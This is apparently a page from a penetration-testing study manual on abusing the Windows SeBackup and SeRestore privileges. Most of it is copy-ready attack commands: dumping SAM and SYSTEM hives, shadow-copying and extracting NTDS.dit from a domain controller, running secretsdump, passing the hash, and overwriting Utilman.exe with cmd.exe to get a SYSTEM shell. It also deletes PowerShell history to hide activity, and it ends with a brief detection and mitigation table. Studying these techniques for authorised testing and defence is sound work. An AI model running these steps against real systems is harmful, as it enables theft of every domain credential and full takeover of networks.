# 🗄️ 10_SeBackup & SeRestore
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** `whoami /priv` shows `SeBackupPrivilege` and/or `SeRestorePrivilege` (often via **Backup Operators** membership). Works on workstations, servers, and **Domain Controllers**.
>
> **FLOW:** CONFIRM PRIV → PICK READ (SeBackup) or WRITE (SeRestore) → COPY HIVES / NTDS → DUMP OFFLINE → PASS-THE-HASH
>
> **PRIMARY CHECKS:** `whoami /priv`, `net localgroup "Backup Operators"`, `reg save`, `diskshadow`, `robocopy /b`
>
> **GOAL:** Read or write any file on disk **bypassing the DACL**. On a member host → dump `SAM`+`SYSTEM` for the local Administrator hash. On a DC → copy `NTDS.dit` for every domain hash (Backup Operators ≈ Domain Admin).

---

## 🎯 OBJECTIVE

`SeBackupPrivilege` grants read access to **any** object regardless of its ACL (it sets `FILE_FLAG_BACKUP_SEMANTICS`). `SeRestorePrivilege` grants the matching **write** access. Neither gives you a SYSTEM shell directly — they give you the *files* (or the ability to overwrite a file) that lead to SYSTEM/DA. The reflex: **SeBackup = steal the secrets; SeRestore = overwrite a privileged binary.**

> [!WARNING]
> These privileges are usually **Disabled** in `whoami /priv`. The backup/restore APIs and the tools below enable them from your own token automatically — you do **not** need admin to flip them. If a tool complains, enable them in-process (e.g. `Set-SeBackupPrivilege` from the SeBackupPrivilegeUtils / PrivFu modules).

---

# 🔎 01 — DISCOVERY

## Automated
```powershell
.\winPEAS.exe quiet cmd          # flags SeBackup/SeRestore + Backup Operators
```

## Manual
```cmd
whoami /priv | findstr /i "SeBackup SeRestore"
net localgroup "Backup Operators"
whoami /groups | findstr /i "Backup"
```

> [!CHECK]
> **Look for:**
> - `SeBackupPrivilege` / `SeRestorePrivilege` present (Enabled **or** Disabled — both are fine).
> - Membership in **Backup Operators** (grants both, plus remote registry).
> - Are you on a **DC**? (`systeminfo | findstr /i domain`, or role) → go straight for `NTDS.dit`.

---

# 🧭 02 — DECISION TREE
```text
                 SeBackup / SeRestore present
                          │
          ┌───────────────┴────────────────┐
          ▼                                 ▼
     SeBackup (READ)                   SeRestore (WRITE)
          │                                 │
   ┌──────┴───────┐                 overwrite a protected file
   ▼              ▼                  (service bin, utilman.exe,
 Member host    Domain Controller    sethc.exe, a DLL a SYSTEM
   │              │                   service loads)
 reg save SAM   diskshadow + robocopy/b         │
 + SYSTEM       copy NTDS.dit + SYSTEM hive      ▼
   │              │                         SYSTEM / RCE
   ▼              ▼
 secretsdump    secretsdump -ntds
 LOCAL          LOCAL  → ALL domain hashes
   │
   ▼
 PTH local Admin / DA
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — SeBackup: dump local SAM (member host)

> [!WHEN]
> Any non-DC host where you hold SeBackup. Fastest local-Admin hash.

### EXPLOIT
```cmd
:: Save the hives (reg save honors backup semantics with the privilege)
reg save HKLM\SAM     C:\Temp\SAM
reg save HKLM\SYSTEM  C:\Temp\SYSTEM
reg save HKLM\SECURITY C:\Temp\SECURITY
```
### Exfil + crack offline (attacker box)
```bash
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
# → Administrator:500:aad3b...:<NTLM>:::
```
### VERIFY / USE
```bash
impacket-psexec Administrator@<target> -hashes :<NTLM>   # or evil-winrm -H <NTLM>
```

---

## Attack Vector 2 — SeBackup on a DC: steal `NTDS.dit`

> [!WHEN]
> You are on (or can run commands on) a **Domain Controller** with SeBackup — the classic **Backup Operators → Domain Admin** path. `NTDS.dit` is locked, so snapshot it with `diskshadow` and copy with `robocopy /b` (backup mode).

### EXPLOIT
```cmd
:: 1) diskshadow script (saves to C:\Temp\shadow.txt)
echo set context persistent nowriters > C:\Temp\shadow.txt
echo add volume c: alias rtfm           >> C:\Temp\shadow.txt
echo create                              >> C:\Temp\shadow.txt
echo expose %rtfm% z:                    >> C:\Temp\shadow.txt
diskshadow /s C:\Temp\shadow.txt

:: 2) copy the locked DB out of the shadow copy using backup mode
robocopy /b z:\Windows\NTDS C:\Temp NTDS.dit

:: 3) grab the SYSTEM hive for the boot key
reg save HKLM\SYSTEM C:\Temp\SYSTEM
```
### Dump offline (attacker box)
```bash
impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL
# → every domain account hash, incl. krbtgt (→ Golden Ticket) and Domain Admins
```

> [!TIP]
> No diskshadow? Alternatives for the locked `NTDS.dit`: `wbadmin` backup/restore, the `esentutl /y /vss` trick, or the **SeBackupPrivilegeCmdLets** PowerShell module (`Copy-FileSeBackupPrivilege z:\...\ntds.dit C:\Temp\ntds.dit`).

---

## Attack Vector 3 — SeRestore: overwrite a privileged file → SYSTEM

> [!WHEN]
> You hold **SeRestore** (write-anything). Turn arbitrary write into code execution by clobbering something a high-priv context runs.

### Common targets
```text
- C:\Windows\System32\Utilman.exe  → replace with cmd.exe, trigger at lock screen (Win+U)
- C:\Windows\System32\sethc.exe     → sticky-keys (5x Shift) backdoor
- A service's ImagePath binary that runs as SYSTEM → replace, then restart service
- A DLL that a SYSTEM service/process loads from a writable search path
- Registry: write to protected HKLM keys (e.g., an IFEO Debugger on a SYSTEM-launched exe)
```
### EXPLOIT (utilman example)
```cmd
:: with SeRestore you can overwrite the protected binary
copy /y C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe
:: at the logon screen press Win+U  → SYSTEM cmd
```
```powershell
# If the write needs the privilege flag explicitly, use the restore cmdlet:
Set-SeRestorePrivilege
Copy-FileSeRestorePrivilege .\payload.exe C:\Windows\System32\Utilman.exe
```

> [!DANGER]
> Overwriting `utilman.exe`/`sethc.exe` on a live engagement is noisy and hard to cleanly revert — **back up the original first** (`copy Utilman.exe Utilman.bak`) and restore it in cleanup. Prefer the service-binary or DLL route when a revert matters.

---

# 🧪 04 — VERIFICATION
```cmd
whoami                     :: after triggering → nt authority\system
dir C:\Temp\NTDS.dit       :: confirm the copy exists and is non-zero
```
```bash
# offline proof: secretsdump returns hashes without error
```
> [!SUCCESS]
> You hold the local Administrator hash (member) or the full NTDS dump (DC). PTH or craft a Golden Ticket from `krbtgt`.

---

# 🧹 05 — CLEANUP
```cmd
:: remove copied secrets
del C:\Temp\SAM C:\Temp\SYSTEM C:\Temp\SECURITY C:\Temp\NTDS.dit C:\Temp\shadow.txt
:: tear down the shadow copy
diskshadow /s -  &  :: or: delete shadows (via vssadmin where available)
:: restore any overwritten binary
copy /y C:\Windows\System32\Utilman.bak C:\Windows\System32\Utilman.exe
powershell -c "Remove-Item (Get-PSReadlineOption).HistorySavePath -EA 0"
```

---

# 🗺️ 06 — EXAM MENTAL MODEL
```text
SeBACKUP  = READ anything   → reg save SAM/SYSTEM  (member)
                            → diskshadow + robocopy /b NTDS.dit (DC)
SeRESTORE = WRITE anything  → overwrite utilman/service bin/DLL → SYSTEM
Backup Operators group = you get BOTH + remote registry ≈ Domain Admin on a DC
Secrets are read OFFLINE with:  secretsdump ... LOCAL
```

---

# ⚡ 07 — QUICK REFERENCE
| Goal | Command |
| --- | --- |
| Confirm | `whoami /priv \| findstr /i "SeBackup SeRestore"` |
| Dump SAM (member) | `reg save HKLM\SAM C:\Temp\SAM` + `reg save HKLM\SYSTEM C:\Temp\SYSTEM` |
| Shadow copy | `diskshadow /s script.txt` → `expose %alias% z:` |
| Copy locked NTDS | `robocopy /b z:\Windows\NTDS C:\Temp NTDS.dit` |
| PS copy w/ priv | `Copy-FileSeBackupPrivilege z:\...\ntds.dit C:\Temp\ntds.dit` |
| Offline dump | `impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL` |
| SeRestore → SYSTEM | overwrite `Utilman.exe` with `cmd.exe`, trigger Win+U |

---

# 🛡️ 08 — DEFENSIVE NOTES
| Attack Vector | Detection | Mitigation |
| --- | --- | --- |
| NTDS theft via shadow copy | Event ID 8222 (shadow copy created); `diskshadow`/`robocopy` process creation on a DC | Remove non-essential members from Backup Operators; monitor VSS on DCs |
| SAM/SYSTEM `reg save` | Event ID 4688 for `reg.exe save`; file writes of hive names | Strip SeBackup from service/standard accounts; Credential Guard |
| SeRestore binary overwrite | FIM on `System32` (utilman/sethc), Event ID 4663 | Enforce least privilege on SeRestore; application allow-listing; monitor sethc/utilman |

---

# 🧠 09 — MUST REMEMBER
> [!ABSTRACT]
> **SeBackup/SeRestore don't pop a shell — they hand you the keys.** Read = hives and `NTDS.dit`; Write = clobber a SYSTEM-run file. On a DC, a user in **Backup Operators** is effectively Domain Admin: snapshot, copy `NTDS.dit`, dump offline, Golden Ticket.

> [!TLDR]
> **1. `whoami /priv` → 2. SeBackup? read SAM (member) or NTDS (DC) → 3. SeRestore? overwrite utilman/service bin → 4. `secretsdump ... LOCAL` → 5. PTH / Golden Ticket.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🎖️ 03_Privileges]] · [[🔑 15_Credentials]] · [[🏰 12_NTDS]] · [[👑 17_BuiltIn_Groups]] · [[🪙 Golden-Ticket]]
